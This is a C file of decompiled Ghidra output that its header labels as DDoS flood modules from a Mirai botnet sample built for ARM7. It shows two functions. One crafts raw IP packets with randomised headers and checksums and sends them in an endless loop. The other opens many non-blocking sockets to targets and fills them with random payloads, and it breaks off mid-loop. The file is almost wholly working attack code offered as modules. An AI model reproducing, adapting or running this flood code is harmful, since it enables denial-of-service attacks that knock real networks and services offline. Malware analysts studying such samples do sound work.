/*
 * Wowowcow Mirai ARM7 — DDoS flood modules (ICMP, TCP SYN/ACK, VSE, UDP reflection — from v1 b741717c)
 * Auto-extracted clean module from Ghidra decompilation (no libc/glibc noise)
 */

// ---------------------------------------------------------
// Function: FUN_0003b15c @ 0003b15c
// ---------------------------------------------------------

void FUN_0003b15c(int param_1)

{
  bool bVar1;
  byte *pbVar2;
  char cVar3;
  undefined2 uVar4;
  int iVar5;
  undefined1 *puVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  uint uVar17;
  undefined4 uVar18;
  uint uVar19;
  char *pcVar20;
  uint uVar21;
  int extraout_r2;
  uint uVar22;
  uint uVar23;
  char *pcVar24;
  uint uVar25;
  uint uVar26;
  uint *puVar27;
  uint uVar28;
  uint uVar29;
  uint uVar30;
  uint uVar31;
  uint uVar32;
  byte bVar33;
  uint uVar34;
  int iVar35;
  uint uVar36;
  uint uVar37;
  int iVar38;
  undefined2 *puVar39;
  uint uVar40;
  bool bVar41;
  uint local_80;
  int local_6c;
  int local_44;
  undefined4 local_38;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar24 = *(char **)(param_1 + 0x18);
  local_34 = 0;
  if (pcVar24 == (char *)0x0) {
    local_6c = 0;
    uVar34 = 0x20;
    uVar28 = 0;
    uVar31 = 0;
    local_80 = 0;
    local_44 = 0;
    bVar1 = false;
  }
  else {
    uVar34 = 0x20;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x02') {
          if (*(undefined2 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined2 *)0x0) {
            uVar34 = FUN_0005d280(**(undefined2 **)(pcVar24 + iVar15 * 0xc + 4));
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
    }
    uVar31 = 0;
    local_80 = 0;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x03') {
          if (*(undefined2 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined2 *)0x0) {
            local_80 = FUN_0005d280(**(undefined2 **)(pcVar24 + iVar15 * 0xc + 4));
            goto LAB_0003b268;
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
      local_80 = 0;
    }
LAB_0003b268:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x04') {
          if (*(undefined2 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined2 *)0x0) {
            uVar31 = FUN_0005d280(**(undefined2 **)(pcVar24 + iVar15 * 0xc + 4));
            goto LAB_0003b2c4;
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
      uVar31 = 0;
    }
LAB_0003b2c4:
    if (*(int *)(param_1 + 0x10) < 1) {
      bVar1 = false;
      iVar15 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x05') {
          if (*(undefined4 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005d278(**(undefined4 **)(pcVar24 + iVar15 * 0xc + 4));
            bVar1 = cVar3 == '\0';
            goto LAB_0003b33c;
          }
          break;
        }
        iVar15 = iVar15 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar15);
      bVar1 = false;
LAB_0003b33c:
      iVar15 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar15) {
      iVar16 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x06') {
          local_44 = 0;
          local_6c = *(int *)(pcVar24 + iVar16 * 0xc + 4);
          uVar28 = *(uint *)(pcVar24 + iVar16 * 0xc + 8);
          if (bVar1) goto LAB_0003b3b4;
          goto LAB_0003b3ec;
        }
        iVar16 = iVar16 + 1;
        pcVar20 = pcVar20 + 0xc;
      } while (iVar15 != iVar16);
    }
    local_6c = 0;
    uVar28 = 0;
    if (bVar1) {
LAB_0003b3b4:
      uVar17 = uVar28;
      if (local_6c == 0) {
        uVar17 = uVar34;
      }
      local_44 = FUN_00039f44(uVar17 & 0xffff,local_80,uVar31,local_6c,&local_34);
    }
    else {
      local_44 = 0;
      local_6c = 0;
    }
  }
LAB_0003b3ec:
  iVar15 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar15 != 0) && (iVar16 = FUN_0005d44c(2,3,1), iVar16 != -1)) {
    local_38 = 1;
    iVar5 = FUN_0005d34c(iVar16,0,3,&local_38,4);
    if (iVar5 != -1) {
      iVar5 = *(int *)(param_1 + 0xc);
      if (0 < iVar5) {
        iVar38 = 0;
        iVar35 = 0;
        do {
          iVar5 = *(int *)(param_1 + 0x14);
          puVar6 = (undefined1 *)FUN_0005aa20(0x5e6,1);
          *(undefined1 **)(iVar15 + iVar35 * 4) = puVar6;
          FUN_00061140(puVar6 + 1,0,0x5e5);
          *(undefined2 *)(puVar6 + 8) = 0x640;
          *puVar6 = 0x45;
          *(short *)(puVar6 + 4) = (short)DAT_00086880 + (short)DAT_00086868;
          uVar29 = DAT_00086870 ^ DAT_00086880;
          uVar25 = DAT_00086874 ^ DAT_00086884;
          uVar17 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar17 ^ DAT_00086870 << 0x11;
          DAT_00086880 = uVar25 << 0xd | uVar29 >> 0x13;
          DAT_00086884 = uVar29 << 0xd | uVar25 >> 0x13;
          uVar21 = DAT_0008687c ^ DAT_0008686c;
          DAT_0008687c = uVar21 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086874 = uVar21 ^ DAT_00086874;
          DAT_00086868 = uVar29 ^ DAT_00086868;
          DAT_0008686c = uVar25 ^ DAT_0008686c;
          DAT_00086870 = uVar17 ^ DAT_00086870;
          uVar4 = FUN_0005d1a8((local_34 & 0xffff) + 0x1c & 0xffff);
          uVar18 = *(undefined4 *)(iVar5 + iVar38);
          *(undefined2 *)(puVar6 + 2) = uVar4;
          *(undefined4 *)(puVar6 + 0x10) = uVar18;
          uVar18 = FUN_00051bac();
          *(undefined4 *)(puVar6 + 0xc) = uVar18;
          *(undefined4 *)(puVar6 + 0x14) = 8;
          iVar38 = iVar38 + 0x18;
          iVar35 = iVar35 + 1;
          *(short *)(puVar6 + 0x18) = (short)DAT_00086880 + (short)DAT_00086868;
          uVar17 = DAT_00086870 ^ DAT_00086880;
          uVar22 = uVar17 ^ DAT_00086868;
          uVar21 = DAT_00086874 ^ DAT_00086884;
          uVar29 = uVar21 << 0xd | uVar17 >> 0x13;
          *(short *)(puVar6 + 0x1a) = (short)uVar29 + (short)uVar22;
          uVar25 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
          uVar26 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11 ^ uVar22;
          uVar32 = uVar26 ^ uVar25;
          DAT_00086878 = uVar26 ^ uVar25 << 0x11;
          uVar26 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
          uVar30 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf) ^
                   uVar21 ^ DAT_0008686c;
          DAT_00086874 = uVar30 ^ uVar26;
          uVar17 = uVar26 ^ (uVar17 << 0xd | uVar21 >> 0x13);
          DAT_0008686c = uVar17 ^ uVar21 ^ DAT_0008686c;
          uVar29 = uVar25 ^ uVar29;
          DAT_0008687c = uVar30 ^ (uVar26 << 0x11 | uVar25 >> 0xf);
          iVar5 = *(int *)(param_1 + 0xc);
          DAT_00086868 = uVar29 ^ uVar22;
          DAT_00086880 = uVar17 << 0xd | uVar29 >> 0x13;
          DAT_00086884 = uVar29 << 0xd | uVar17 >> 0x13;
          DAT_00086870 = uVar32;
        } while (iVar35 < iVar5);
      }
      if (local_6c == 0) {
        uVar28 = uVar34;
      }
      uVar28 = uVar28 & 0xffff;
      uVar34 = local_80;
      if (uVar31 == 0) {
        uVar34 = uVar28;
      }
      if (local_80 == 0) {
        uVar34 = uVar28;
      }
      do {
        do {
        } while (iVar5 < 1);
        iVar35 = 0;
        do {
          puVar27 = (uint *)(*(int *)(param_1 + 0x14) + iVar35 * 0x18);
          if ((char)puVar27[1] != ' ') {
            bVar33 = 0x20 - (char)puVar27[1];
            uVar21 = FUN_0005d1a0(-1 << (uint)bVar33);
            uVar26 = DAT_00086870 ^ DAT_00086880;
            uVar22 = DAT_00086874 ^ DAT_00086884;
            uVar25 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar25 ^ DAT_00086870 << 0x11;
            DAT_00086884 = uVar26 << 0xd | uVar22 >> 0x13;
            uVar17 = DAT_00086874 << 0x11;
            DAT_00086874 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^ (uVar17 | DAT_00086870 >> 0xf);
            uVar29 = puVar27[3];
            uVar17 = DAT_00086880 + DAT_00086868;
            DAT_00086868 = uVar26 ^ DAT_00086868;
            DAT_0008686c = uVar22 ^ DAT_0008686c;
            DAT_00086870 = uVar25 ^ DAT_00086870;
            DAT_00086880 = uVar22 << 0xd | uVar26 >> 0x13;
            uVar17 = FUN_0005d1a0(uVar17 & ~(-1 << (uint)bVar33));
            uVar17 = uVar17 | uVar29 & uVar21;
            puVar27[3] = uVar17;
            *puVar27 = uVar17;
          }
          puVar39 = *(undefined2 **)(iVar15 + iVar35 * 4);
          uVar17 = local_34;
          if (!bVar1) {
            if (local_6c == 0) {
              uVar17 = uVar34;
              if (local_80 != 0 && local_80 < uVar31) {
                uVar29 = DAT_0008687c ^ DAT_0008686c;
                uVar21 = DAT_00086878 ^ DAT_00086868;
                DAT_00086878 = uVar21 ^ DAT_00086870 << 0x11;
                uVar25 = DAT_00086870 ^ DAT_00086880;
                bVar41 = CARRY4(DAT_00086880,DAT_00086868);
                iVar38 = DAT_00086880 + DAT_00086868;
                uVar17 = DAT_00086874 ^ DAT_00086884;
                DAT_0008687c = uVar29 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                DAT_00086880 = uVar17 << 0xd | uVar25 >> 0x13;
                iVar5 = DAT_00086884 + DAT_0008686c;
                DAT_00086884 = uVar25 << 0xd | uVar17 >> 0x13;
                DAT_00086868 = uVar25 ^ DAT_00086868;
                DAT_0008686c = uVar17 ^ DAT_0008686c;
                DAT_00086870 = uVar21 ^ DAT_00086870;
                DAT_00086874 = uVar29 ^ DAT_00086874;
                FUN_00037430(iVar38,iVar5 + (uint)bVar41,(uVar31 - local_80) + 1,
                             (uint)(0xfffffffe < uVar31 - local_80) - (uint)(uVar31 < local_80));
                uVar17 = extraout_r2 + local_80;
              }
              local_34 = uVar17;
              local_44 = thunk_FUN_0005b8cc(uVar17);
              if (local_44 == 0) goto LAB_0003b970;
              uVar25 = 0;
              uVar21 = DAT_00086868;
              if (uVar17 < 8) {
                if (uVar17 != 0) {
LAB_0003ba18:
                  uVar21 = DAT_00086878 ^ DAT_00086868;
                  uVar26 = DAT_0008687c ^ DAT_0008686c;
                  DAT_00086878 = uVar21 ^ DAT_00086870 << 0x11;
                  uVar29 = DAT_00086870 ^ DAT_00086880;
                  uVar22 = DAT_00086874 ^ DAT_00086884;
                  DAT_0008687c = uVar26 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  local_30 = DAT_00086880 + DAT_00086868;
                  local_2c = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                  DAT_00086868 = uVar29 ^ DAT_00086868;
                  DAT_0008686c = uVar22 ^ DAT_0008686c;
                  DAT_00086870 = uVar21 ^ DAT_00086870;
                  DAT_00086874 = uVar26 ^ DAT_00086874;
                  DAT_00086880 = uVar22 << 0xd | uVar29 >> 0x13;
                  DAT_00086884 = uVar29 << 0xd | uVar22 >> 0x13;
                  FUN_00036ed0(local_44 + uVar25,&local_30,uVar17 - uVar25);
                }
              }
              else {
                do {
                  *(int *)(local_44 + uVar25) = DAT_00086880 + uVar21;
                  uVar26 = DAT_0008687c ^ DAT_0008686c;
                  uVar22 = DAT_00086874 ^ DAT_00086884;
                  ((int *)(local_44 + uVar25))[1] =
                       DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,uVar21);
                  DAT_0008686c = uVar22 ^ DAT_0008686c;
                  DAT_0008687c = uVar26 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  uVar29 = DAT_00086870 ^ DAT_00086880;
                  DAT_00086868 = uVar29 ^ uVar21;
                  DAT_00086874 = uVar26 ^ DAT_00086874;
                  DAT_00086884 = uVar29 << 0xd | uVar22 >> 0x13;
                  DAT_00086880 = uVar22 << 0xd | uVar29 >> 0x13;
                  uVar21 = DAT_00086878 ^ uVar21;
                  DAT_00086878 = uVar21 ^ DAT_00086870 << 0x11;
                  DAT_00086870 = uVar21 ^ DAT_00086870;
                  uVar29 = uVar25 + 0x10;
                  uVar25 = uVar25 + 8;
                  uVar21 = DAT_00086868;
                } while (uVar29 <= uVar17);
                if (uVar25 < uVar17) goto LAB_0003ba18;
              }
            }
            else {
              local_34 = uVar28;
              local_44 = thunk_FUN_0005b8cc(uVar28);
              if (local_44 != 0) {
                FUN_00036ed0(local_44,local_6c,uVar28);
                goto LAB_0003babc;
              }
LAB_0003b970:
              local_44 = 0;
            }
LAB_0003babc:
            uVar17 = local_34;
            FUN_00036ed0(puVar39 + 0xe,local_44,local_34);
          }
          *(uint *)(puVar39 + 8) = *puVar27;
          uVar32 = DAT_00086880;
          uVar25 = DAT_0008686c;
          uVar21 = DAT_00086868;
          puVar39[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar30 = DAT_0008687c;
          uVar26 = DAT_00086878;
          uVar22 = DAT_00086874;
          uVar29 = DAT_00086870;
          uVar32 = DAT_00086870 ^ uVar32;
          uVar19 = DAT_00086874 ^ DAT_00086884;
          uVar36 = uVar19 << 0xd | uVar32 >> 0x13;
          uVar40 = uVar32 ^ uVar21;
          uVar18 = FUN_0005d1a8(uVar17 + 0x1c & 0xffff);
          puVar39[5] = 0;
          puVar39[0xc] = (short)uVar36 + (short)uVar40;
          uVar26 = uVar26 ^ uVar21;
          uVar23 = uVar26 ^ uVar29;
          uVar36 = uVar23 ^ uVar36;
          uVar21 = uVar26 ^ uVar29 << 0x11 ^ uVar40;
          uVar40 = uVar36 ^ uVar40;
          uVar26 = uVar21 ^ uVar23;
          uVar37 = uVar21 ^ uVar23 << 0x11 ^ uVar40;
          DAT_00086878 = uVar37 ^ uVar26 << 0x11;
          puVar39[1] = (short)uVar18;
          uVar30 = uVar30 ^ uVar25;
          uVar21 = uVar30 ^ uVar22;
          uVar25 = uVar19 ^ uVar25;
          uVar29 = uVar30 ^ (uVar22 << 0x11 | uVar29 >> 0xf) ^ uVar25;
          uVar30 = uVar21 ^ (uVar32 << 0xd | uVar19 >> 0x13);
          uVar25 = uVar30 ^ uVar25;
          uVar22 = uVar29 ^ (uVar21 << 0x11 | uVar23 >> 0xf) ^ uVar25;
          uVar29 = uVar29 ^ uVar21;
          DAT_00086874 = uVar22 ^ uVar29;
          DAT_00086870 = uVar37 ^ uVar26;
          DAT_0008687c = uVar22 ^ (uVar29 << 0x11 | uVar26 >> 0xf);
          uVar29 = uVar29 ^ (uVar36 << 0xd | uVar30 >> 0x13);
          DAT_0008686c = uVar29 ^ uVar25;
          uVar21 = uVar30 << 0xd | uVar36 >> 0x13;
          uVar26 = uVar26 ^ uVar21;
          DAT_00086868 = uVar26 ^ uVar40;
          DAT_00086884 = uVar26 << 0xd | uVar29 >> 0x13;
          DAT_00086880 = uVar29 << 0xd | uVar26 >> 0x13;
          puVar39[0xd] = (short)uVar21 + (short)uVar40;
          iVar5 = FUN_0005d280(*puVar39);
          iVar38 = FUN_0005d280(puVar39[1]);
          iVar7 = FUN_0005d280(puVar39[2]);
          iVar8 = FUN_0005d280(puVar39[3]);
          iVar9 = FUN_0005d280(puVar39[4]);
          iVar10 = FUN_0005d280(puVar39[5]);
          iVar11 = FUN_0005d280(puVar39[6]);
          iVar12 = FUN_0005d280(puVar39[7]);
          iVar13 = FUN_0005d280(puVar39[8]);
          iVar14 = FUN_0005d280(puVar39[9]);
          uVar21 = iVar5 + iVar38 + iVar7 + iVar8 + iVar9 + iVar10 + iVar11 + iVar12 + iVar13 +
                   iVar14;
          if (0xffff < uVar21) {
            do {
              uVar21 = (uVar21 >> 0x10) + (uVar21 & 0xffff);
            } while (uVar21 >> 0x10 != 0);
          }
          puVar39[5] = ~(ushort)uVar21;
          uVar21 = 0;
          puVar39[0xb] = 0;
          pbVar2 = (byte *)(puVar39 + 10);
          for (uVar17 = uVar17 + 8; 1 < uVar17; uVar17 = uVar17 - 2) {
            iVar5 = FUN_0005d280(*(undefined2 *)pbVar2);
            uVar21 = uVar21 + iVar5;
            pbVar2 = pbVar2 + 2;
          }
          if (uVar17 != 0) {
            uVar21 = uVar21 + *pbVar2;
          }
          if (0xffff < uVar21) {
            do {
              uVar21 = (uVar21 >> 0x10) + (uVar21 & 0xffff);
            } while (uVar21 >> 0x10 != 0);
          }
          puVar39[0xb] = ~(ushort)uVar21;
          uVar18 = FUN_0005d280(uVar18);
          FUN_0005d31c(iVar16,puVar39,uVar18,0,puVar27 + 2,0x10);
          if (!bVar1) {
            thunk_FUN_0005ae1c(local_44);
          }
          iVar5 = *(int *)(param_1 + 0xc);
          iVar35 = iVar35 + 1;
        } while (iVar35 < iVar5);
      } while( true );
    }
    FUN_00062d9c(iVar16);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0003e4c0 @ 0003e4c0
// ---------------------------------------------------------

void FUN_0003e4c0(int param_1)

{
  undefined2 uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  undefined4 *puVar8;
  char *pcVar9;
  int extraout_r2;
  uint uVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint *puVar14;
  uint uVar15;
  uint *puVar16;
  char *pcVar17;
  int iVar18;
  uint uVar19;
  undefined4 uVar20;
  undefined1 *puVar21;
  uint uVar22;
  bool bVar23;
  undefined8 uVar24;
  undefined1 local_7128 [28672];
  int local_128;
  int local_124;
  uint local_120;
  uint local_11c;
  uint local_118;
  uint local_114;
  uint local_110;
  int local_10c;
  uint local_108;
  uint local_104;
  uint local_100;
  uint *local_fc;
  uint *local_f8;
  uint local_f4;
  undefined1 *local_f0;
  int local_ec;
  uint local_e8;
  uint local_e4;
  undefined4 local_e0;
  int local_dc;
  undefined8 local_d8;
  undefined8 uStack_d0;
  uint local_c8 [4];
  uint local_b8;
  undefined4 uStack_b4;
  uint local_a8;
  undefined4 uStack_a4;
  uint local_98;
  undefined4 uStack_94;
  uint local_88;
  undefined4 uStack_84;
  uint local_78;
  undefined4 uStack_74;
  uint local_68;
  undefined4 uStack_64;
  uint local_58;
  undefined4 uStack_54;
  int local_48;
  int local_44;
  
  pcVar17 = *(char **)(param_1 + 0x18);
  if (pcVar17 == (char *)0x0) {
    uVar12 = 0x200;
    local_ec = 0;
    uVar20 = 0;
    local_e4 = 0;
    uVar15 = 0;
    local_120 = 0;
  }
  else {
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar6 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\0') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            uVar20 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            iVar6 = *(int *)(param_1 + 0x10);
            goto joined_r0x0003e560;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
    }
    uVar20 = 0;
    iVar6 = *(int *)(param_1 + 0x10);
joined_r0x0003e560:
    uVar12 = 0x200;
    if (0 < iVar6) {
      uVar12 = 0x200;
      iVar7 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\x02') {
          if (*(undefined2 **)(pcVar17 + iVar7 * 0xc + 4) != (undefined2 *)0x0) {
            uVar12 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar7 * 0xc + 4));
          }
          break;
        }
        iVar7 = iVar7 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (iVar6 != iVar7);
    }
    iVar6 = 0;
    uVar15 = 0;
    local_120 = 0;
    pcVar9 = pcVar17;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar9 == '\x03') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            local_120 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            goto LAB_0003e620;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
      local_120 = 0;
    }
LAB_0003e620:
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003e670:
      iVar6 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar6 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\x04') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            uVar15 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            goto LAB_0003e670;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
      uVar15 = 0;
      iVar6 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar6) {
      iVar7 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\x06') {
          uVar10 = *(uint *)(pcVar17 + iVar7 * 0xc + 8);
          local_ec = *(int *)(pcVar17 + iVar7 * 0xc + 4);
          goto LAB_0003e6cc;
        }
        iVar7 = iVar7 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (iVar6 != iVar7);
    }
    uVar10 = 0;
    local_ec = 0;
LAB_0003e6cc:
    local_e4 = uVar10;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar6 = 0;
      pcVar9 = pcVar17;
      do {
        if (*pcVar9 == '\n') {
          if (*(undefined2 **)(pcVar17 + iVar6 * 0xc + 4) != (undefined2 *)0x0) {
            uVar2 = FUN_0005d280(**(undefined2 **)(pcVar17 + iVar6 * 0xc + 4));
            local_110 = uVar2;
            if (0x3ff < uVar2) {
              local_110 = 0x400;
            }
            local_f0 = (undefined1 *)((int)&local_128 - (local_110 * 0x1c + 7 & 0x1fff8));
            if (uVar2 != 0) goto LAB_0003e77c;
            local_10c = 1;
            goto LAB_0003e7f0;
          }
          break;
        }
        iVar6 = iVar6 + 1;
        pcVar9 = pcVar9 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar6);
    }
  }
  local_f0 = local_7128;
  local_110 = 0x400;
LAB_0003e77c:
  local_e8 = uVar15;
  iVar18 = *(int *)(param_1 + 0xc);
  iVar7 = *(int *)(param_1 + 0x14);
  uVar1 = FUN_0005d1a8(uVar20);
  iVar6 = 0;
  uVar15 = 0;
  do {
    iVar11 = uVar15 - ((int)uVar15 / iVar18) * iVar18;
    puVar8 = (undefined4 *)(local_f0 + iVar6);
    *puVar8 = 0xffffffff;
    uVar15 = uVar15 + 1;
    iVar6 = iVar6 + 0x1c;
    *(undefined2 *)(puVar8 + 3) = 2;
    puVar8[1] = 0;
    puVar8[2] = 0;
    *(undefined2 *)((int)puVar8 + 0xe) = uVar1;
    puVar8[4] = *(undefined4 *)(iVar7 + iVar11 * 0x18);
  } while (local_110 != uVar15);
  local_10c = 0;
  uVar10 = local_e4;
  uVar15 = local_e8;
LAB_0003e7f0:
  uVar2 = 0;
  uVar20 = 0;
  iVar6 = 0;
  iVar7 = 0;
  if (local_ec == 0) {
    uVar10 = uVar12;
  }
  uVar10 = uVar10 & 0xffff;
  local_104 = local_120;
  if (uVar15 == 0) {
    local_104 = uVar10;
  }
  if (local_120 == 0) {
    local_104 = uVar10;
  }
  local_124 = (uVar15 - local_120) + 1;
  local_128 = (uint)(0xfffffffe < uVar15 - local_120) - (uint)(uVar15 < local_120);
  local_108 = (uint)(local_120 == 0 || uVar15 <= local_120);
  uVar15 = local_110;
  puVar21 = local_f0;
  local_100 = uVar10;
  do {
    do {
      local_dc = 0;
      local_e0 = 4;
    } while (local_10c != 0);
    uVar12 = 0;
    do {
      uVar4 = local_100;
      puVar14 = (uint *)(puVar21 + uVar12 * 0x1c);
      puVar16 = puVar14 + 1;
      uVar3 = *puVar16;
      if (uVar3 == 0) {
        uVar4 = FUN_0005d44c(2,1,0);
        *puVar14 = uVar4;
        if (uVar4 != 0xffffffff) {
          uVar3 = FUN_0005a8bc(uVar4,3,0);
          FUN_0005a8bc(uVar4,4,uVar3 | 0x800);
          piVar5 = (int *)FUN_0005a858();
          *piVar5 = 0;
          iVar18 = FUN_0005d0ec(*puVar14,puVar14 + 3);
          bVar23 = iVar18 == -1;
          if (bVar23) {
            iVar18 = *piVar5;
          }
          if (bVar23 && iVar18 == 0x73) {
            *puVar16 = 1;
            uVar4 = FUN_00062d38();
            puVar14[2] = uVar4;
          }
          else {
            FUN_00062d9c(*puVar14);
            puVar14[2] = 0;
          }
        }
      }
      else if (uVar3 == 2) {
        if (local_ec == 0) {
          uVar3 = local_104;
          local_fc = puVar16;
          local_f8 = puVar14;
          local_f4 = uVar12;
          if (local_108 == 0) {
            uVar3 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar3 ^ DAT_00086870 << 0x11;
            uVar19 = DAT_00086870 ^ DAT_00086880;
            uVar22 = DAT_0008687c ^ DAT_0008686c;
            uVar10 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar22 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            bVar23 = CARRY4(DAT_00086880,DAT_00086868);
            iVar11 = DAT_00086880 + DAT_00086868;
            iVar18 = DAT_00086884 + DAT_0008686c;
            DAT_00086884 = uVar19 << 0xd | uVar10 >> 0x13;
            DAT_00086868 = uVar19 ^ DAT_00086868;
            DAT_0008686c = uVar10 ^ DAT_0008686c;
            DAT_00086870 = uVar3 ^ DAT_00086870;
            DAT_00086874 = uVar22 ^ DAT_00086874;
            DAT_00086880 = uVar10 << 0xd | uVar19 >> 0x13;
            FUN_00037430(iVar11,iVar18 + (uint)bVar23,local_124,local_128);
            uVar3 = extraout_r2 + local_120;
            uVar10 = uVar4;
          }
          local_e4 = thunk_FUN_0005b8cc();
          if (local_e4 == 0) {
            local_e4 = 0;
          }
          else {
            uVar4 = 0;
            puVar21 = local_f0;
            uVar12 = local_f4;
            puVar14 = local_f8;
            puVar16 = local_fc;
            uVar10 = local_100;
            uVar15 = local_110;
            if (uVar3 < 8) {
              if (uVar3 != 0) {
LAB_0003ecb8:
                local_118 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
                DAT_00086878 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11;
                uVar15 = DAT_00086870 ^ DAT_00086880;
                local_11c = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
                DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^
                               (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                uVar12 = DAT_00086874 ^ DAT_00086884;
                local_48 = DAT_00086880 + DAT_00086868;
                local_44 = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                DAT_00086868 = uVar15 ^ DAT_00086868;
                DAT_0008686c = uVar12 ^ DAT_0008686c;
                DAT_00086870 = local_118;
                DAT_00086874 = local_11c;
                DAT_00086880 = uVar12 << 0xd | uVar15 >> 0x13;
                DAT_00086884 = uVar15 << 0xd | uVar12 >> 0x13;
                local_114 = DAT_00086878;
                FUN_00036ed0(local_e4 + uVar4,&local_48,uVar3 - uVar4);
                uVar12 = local_f4;
                puVar14 = local_f8;
                puVar16 = local_fc;
                uVar10 = local_100;
                uVar15 = local_110;
                puVar21 = local_f0;
              }
            }
            else {
              do {
                uVar19 = DAT_0008687c ^ DAT_0008686c;
                *(int *)(local_e4 + uVar4) = DAT_00086880 + DAT_00086868;
                ((int *)(local_e4 + uVar4))[1] =
                     DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                DAT_0008687c = uVar19 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                uVar13 = DAT_00086870 ^ DAT_00086880;
                uVar22 = DAT_00086874 ^ DAT_00086884;
                DAT_00086874 = uVar19 ^ DAT_00086874;
                DAT_0008686c = uVar22 ^ DAT_0008686c;
                DAT_00086884 = uVar13 << 0xd | uVar22 >> 0x13;
                DAT_00086880 = uVar22 << 0xd | uVar13 >> 0x13;
                uVar19 = DAT_00086878 ^ DAT_00086868;
                DAT_00086868 = uVar13 ^ DAT_00086868;
                DAT_00086878 = uVar19 ^ DAT_00086870 << 0x11;
                DAT_00086870 = uVar19 ^ DAT_00086870;
                uVar19 = uVar4 + 0x10;
                uVar4 = uVar4 + 8;
